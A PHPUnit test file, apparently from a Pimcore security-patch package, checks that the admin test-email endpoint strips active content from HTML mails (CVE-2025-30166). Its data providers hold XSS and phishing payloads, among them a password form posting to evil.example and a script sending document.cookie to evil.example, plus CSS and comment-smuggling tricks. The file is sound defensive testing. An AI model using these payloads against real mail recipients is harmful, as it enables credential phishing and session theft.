<?php

declare(strict_types=1);

namespace Portadesign\PimcoreSecurityPatches\Tests;

#[\PHPUnit\Framework\Attributes\Group('CVE-2025-30166')]
final class TestMailHtmlTest extends \PHPUnit\Framework\TestCase
{
    use \Portadesign\PimcoreSecurityPatches\Tests\Support\AdminUserSession;
    use \Portadesign\PimcoreSecurityPatches\Tests\Support\HostResidueGuard;
    use \Portadesign\PimcoreSecurityPatches\Tests\Support\P5Environment;
    use \Portadesign\PimcoreSecurityPatches\Tests\Support\P5MailCapture;

    private const USERNAME = 'pd-sec-testmail-user';

    private const DOCUMENT_KEY = 'pd-sec-testmail-document';

    private \Pimcore\Model\User $user;

    protected function setUp(): void
    {
        $this->removeDocument();
        $this->deleteUserByName(self::USERNAME);
        $this->user = $this->createAccount(self::USERNAME, 'testmail-admin@example.test', ['emails']);
        $this->authenticate($this->user);
        $this->captureMails();
    }

    protected function tearDown(): void
    {
        $this->releaseMails();
        $this->authenticate(null);
        $this->deleteUserByName(self::USERNAME);
        $this->removeDocument();
    }

    /**
     * @return array<string, array{string, list<string>, list<string>}>
     */
    public static function activeContentProvider(): array
    {
        $rows = [
            'credential form' => [
                '<p>Your session expired.</p><form action="https://evil.example/collect" method="post"><label>Password</label><input type="password" name="pass"><button type="submit">Sign in</button></form>',
                ['<form', '<input', '<button', 'evil.example/collect'],
                ['Your session expired.'],
            ],
            'script element' => [
                '<p>Hello</p><script>document.location="https://evil.example/?c="+document.cookie</script>',
                ['<script', 'document.cookie', 'evil.example'],
                ['Hello'],
            ],
            'event handler attribute' => [
                '<p>Hello</p><img src="https://example.test/a.png" onerror="alert(1)">',
                ['onerror', 'alert(1)'],
                ['Hello', 'https://example.test/a.png'],
            ],
            'javascript url' => [
                '<p>Hello</p><a href="javascript:alert(1)">Click</a>',
                ['javascript:', 'alert(1)'],
                ['Hello', 'Click'],
            ],
            'iframe' => [
                '<p>Hello</p><iframe src="https://evil.example/frame"></iframe>',
                ['<iframe', 'evil.example'],
                ['Hello'],
            ],
            'form hidden behind a comment terminator' => [
                '<p>Hello</p><!-- --!><form action=x><input type=password></form> -->',
                ['<form', '<input', 'type=password'],
                ['Hello'],
            ],
            'form inside a conditional comment' => [
                '<p>Hello</p><!--[if mso]><form action="https://evil.example/collect"><input type="password"></form><![endif]-->',
                ['<form', '<input', 'evil.example'],
                ['Hello'],
            ],
            'style element' => [
                '<p>Hello</p><style>@import url(https://evil.example/x.css); p { background: url(https://evil.example/pixel) }</style>',
                ['<style', '@import', 'evil.example'],
                ['Hello'],
            ],
            'css expression with comment' => [
                '<p style="width: expr/**/ession(alert(1))">Hello</p>',
                ['ession(', 'alert(1)'],
                ['Hello'],
            ],
            'css expression with escape' => [
                '<p style="width: \\65 xpression(alert(1))">Hello</p>',
                ['ession(', 'alert(1)'],
                ['Hello'],
            ],
            'active content in the doctype system identifier' => [
                '<!DOCTYPE html SYSTEM "><form action=https://evil.example/c><input type=password name=p></form>"><html><body><p>Hello</p></body></html>',
                ['<form', '<input', '<script', 'evil.example'],
                ['Hello'],
            ],
            'active content in the system identifier of a public doctype' => [
                '<!DOCTYPE html PUBLIC "x" "><script>alert(1)</script>"><html><body><p>Hello</p></body></html>',
                ['<form', '<input', '<script', 'evil.example'],
                ['Hello'],
            ],
            'select and textarea' => [
                '<p>Hello</p><select name="s"><option>one</option></select><textarea name="t">x</textarea>',
                ['<select', '<option', '<textarea'],
                ['Hello'],
            ],
        ];

        foreach (['object', 'applet', 'svg', 'math', 'template', 'noscript', 'optgroup', 'option', 'datalist', 'xmp', 'noembed', 'noframes', 'frameset', 'plaintext'] as $tag) {
            $rows['removed element ' . $tag] = ['<p>Hello</p><' . $tag . ' data-x="pd-inner">pd-inner</' . $tag . '>', ['<' . $tag, 'pd-inner'], ['Hello']];
        }

        foreach (['base', 'meta', 'link', 'embed', 'frame'] as $tag) {
            $rows['removed void element ' . $tag] = ['<p>Hello</p><' . $tag . ' data-x="pd-inner">', ['<' . $tag, 'pd-inner'], ['Hello']];
        }

        foreach (['src', 'background', 'poster', 'data', 'codebase', 'ping', 'xlink:href'] as $attribute) {
            $rows['javascript url in ' . $attribute] = ['<p>Hello</p><a ' . $attribute . '="javascript:alert(1)">Click</a>', ['javascript:', 'alert(1)'], ['Hello', 'Click']];
        }

        return $rows + [
            'vbscript url' => ['<p>Hello</p><a href="vbscript:msgbox(1)">Click</a>', ['vbscript:', 'msgbox'], ['Hello', 'Click']],
            'mixed case javascript url' => ['<p>Hello</p><a href="JaVaScRiPt:alert(1)">Click</a>', ['alert(1)'], ['Hello', 'Click']],
            'javascript url split by a tab' => ['<p>Hello</p><a href="jav&#x09;ascript:alert(1)">Click</a>', ['alert(1)'], ['Hello', 'Click']],
            'data url on a link' => ['<p>Hello</p><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Click</a>', ['data:'], ['Hello', 'Click']],
            'svg data url on an image' => ['<p>Hello</p><img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=">', ['data:'], ['Hello']],
            'image data url on a link' => ['<p>Hello</p><a href="data:image/png;base64,iVBORw0KGgo=">Click</a>', ['data:'], ['Hello', 'Click']],
            'image data url on an image href' => ['<p>Hello</p><img href="data:image/png;base64,iVBORw0KGgo=">', ['data:'], ['Hello']],
            'image data url on a non-image src' => ['<p>Hello</p><video src="data:image/png;base64,iVBORw0KGgo="></video>', ['data:'], ['Hello']],
            'javascript url that mentions an image data url' => ['<p>Hello</p><img src="javascript:alert(1)//data:image/png;base64,AA">', ['javascript:', 'alert(1)'], ['Hello']],
            'srcdoc attribute' => ['<p>Hello</p><p srcdoc="pd-inner">Text</p>', ['srcdoc', 'pd-inner'], ['Hello', 'Text']],
            'formaction attribute with a https url' => ['<p>Hello</p><p formaction="https://evil.example/x">Text</p>', ['formaction', 'evil.example'], ['Hello', 'Text']],
            'action attribute with a https url' => ['<p>Hello</p><p action="https://evil.example/x">Text</p>', ['action=', 'evil.example'], ['Hello', 'Text']],
            'css expression' => ['<p style="width: expression(alert(1))">Hello</p>', ['expression', 'alert(1)'], ['Hello']],
            'css url' => ['<p style="background: url(https://evil.example/pixel)">Hello</p>', ['url(', 'evil.example'], ['Hello']],
            'css import' => ['<p style="@import \'https://evil.example/x.css\'">Hello</p>', ['@import', 'evil.example'], ['Hello']],
            'css javascript' => ['<p style="list-style: javascript:alert(1)">Hello</p>', ['javascript:', 'alert(1)'], ['Hello']],
            'css behavior' => ['<p style="behavior: pd-inner">Hello</p>', ['behavior', 'pd-inner'], ['Hello']],
            'css binding' => ['<p style="-moz-binding: pd-inner">Hello</p>', ['binding', 'pd-inner'], ['Hello']],
            'processing instruction' => ['<p>Hello</p><?php echo 1 ?>', ['<?php', 'echo 1'], ['Hello']],
            'script and attribute inside a form' => ['<form><script>alert(1)</script><p onclick="alert(2)">Keep me</p></form>', ['<form', '<script', 'alert(', 'onclick'], ['Keep me']],
            'complete document with head' => [
                '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.example"><style>p { color: red }</style></head><body><p>Hello</p><script>alert(1)</script></body></html>',
                ['<meta', '<style', '<script', 'evil.example', '<?xml'],
                ['Hello', '<body>'],
            ],
        ];
    }

    /**
     * @param list<string> $forbidden
     * @param list<string> $kept
     */
    #[\PHPUnit\Framework\Attributes\DataProvider('activeContentProvider')]
    public function testActiveContentIsRemovedFromTheHtmlBody(string $content, array $forbidden, array $kept): void
    {
        $this->sendHtml($content);

        $this->assertCount(1, $this->sentMails);
        $html = $this->sentMails[0]['html'];
        foreach ($forbidden as $needle) {
            $this->assertStringNotContainsStringIgnoringCase($needle, $html);
        }
        foreach ($kept as $needle) {
            $this->assertStringContainsString($needle, $html);
        }
    }

    /**
     * @return array<string, array{string}>
     */
    public static function harmlessHtmlProvider(): array
    {
        return [
            'heading and paragraph' => ['<h1>Newsletter</h1><p>Plain <strong>text</strong> and <em>emphasis</em>.</p>'],
            'https link' => ['<p><a href="https://example.test/page?a=1&amp;b=2">Read more</a></p>'],
            'https image' => ['<p><img src="https://example.test/logo.png" alt="Logo" width="120"></p>'],
            'inline style' => ['<p style="color: red; font-size: 14px">Styled</p>'],
            'image data url' => ['<p><img src="data:image/png;base64,iVBORw0KGgo=" alt="Dot"></p>'],
            'script keyword inside a https url' => ['<p><a href="https://example.test/?next=javascript:home">Read more</a></p>'],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('harmlessHtmlProvider')]
    public function testControlHarmlessHtmlIsSentUnchanged(string $content): void
    {
        $this->sendHtml($content);

        $this->assertCount(1, $this->sentMails);
        $this->assertSame($this->withoutDocumentWrapper($content), $this->withoutDocumentWrapper($this->sentMails[0]['html']));
    }

    public function testTemplateSyntaxInContentAndSubjectIsSentLiterally(): void
    {
        $this->sendMail(['emailType' => 'html', 'content' => '<p>{{7*7}}</p>', 'subject' => 'Subject {{7*7}}']);
        $this->sendMail(['emailType' => 'text', 'content' => 'Text {{7*7}}', 'subject' => 'Subject {{7*7}}']);

        $this->assertCount(2, $this->sentMails);
        $this->assertStringContainsString('<p>{{7*7}}</p>', $this->sentMails[0]['html']);
        $this->assertSame('Subject {{7*7}}', $this->sentMails[0]['subject']);
        $this->assertSame('Text {{7*7}}', $this->sentMails[1]['text']);
        $this->assertSame('Subject {{7*7}}', $this->sentMails[1]['subject']);
    }

    public function testControlTextMailIsSentVerbatim(): void
    {
        $this->sendMail(['emailType' => 'text', 'content' => '<script>alert(1)</script> plain']);

        $this->assertCount(1, $this->sentMails);
        $this->assertSame('<script>alert(1)</script> plain', $this->sentMails[0]['text']);
    }

    public function testDocumentTestMailIsRenderedFromTheDocument(): void
    {
        $document = new \Pimcore\Model\Document\Email();
        $document->setParentId(1);
        $document->setKey(self::DOCUMENT_KEY);
        $document->setController(\Portadesign\PimcoreSecurityPatches\Tests\Support\MailProbeController::class . '::renderAction');
        $document->setSubject('pd-sec-testmail-document');
        $document->setEditables(['greeting' => (new \Pimcore\Model\Document\Editable\Input())->setName('greeting')->setDataFromEditmode('Editor placeholder')]);
        $document->setPublished(true);
        $document->save();

        $this->sendMail([
            'emailType' => 'document',
            'documentPath' => '/' . self::DOCUMENT_KEY,
            'mailParamaters' => json_encode([['key' => 'firstname', 'value' => 'Max']], JSON_THROW_ON_ERROR),
        ]);

        $this->assertCount(1, $this->sentMails);
        $this->assertStringContainsString('<p>Hello Max</p>', $this->sentMails[0]['html']);
        $this->assertStringContainsString('Editor placeholder', $this->sentMails[0]['html']);
    }

    private function removeDocument(): void
    {
        $existing = \Pimcore\Model\Document::getByPath('/' . self::DOCUMENT_KEY);

        if ($existing instanceof \Pimcore\Model\Document) {
            $existing->delete();
        }
    }

    private function withoutDocumentWrapper(string $html): string
    {
        $html = (string) preg_replace('~<!DOCTYPE[^>]*>|</?html>|</?body>~i', '', $html);

        return str_replace("\n", '', $html);
    }

    private function sendHtml(string $content): void
    {
        $this->sendMail(['emailType' => 'html', 'content' => $content]);
    }

    /**
     * @param array<string, string> $parameters
     */
    private function sendMail(array $parameters): void
    {
        $request = \Symfony\Component\HttpFoundation\Request::create(
            uri: '/admin/email/send-test-email',
            method: 'POST',
            parameters: $parameters + ['to' => 'testmail-recipient@example.test', 'from' => 'testmail-sender@example.test', 'subject' => 'Test'],
        );

        $this->adminController(\Pimcore\Bundle\AdminBundle\Controller\Admin\EmailController::class)->sendTestEmailAction($request);
    }
}
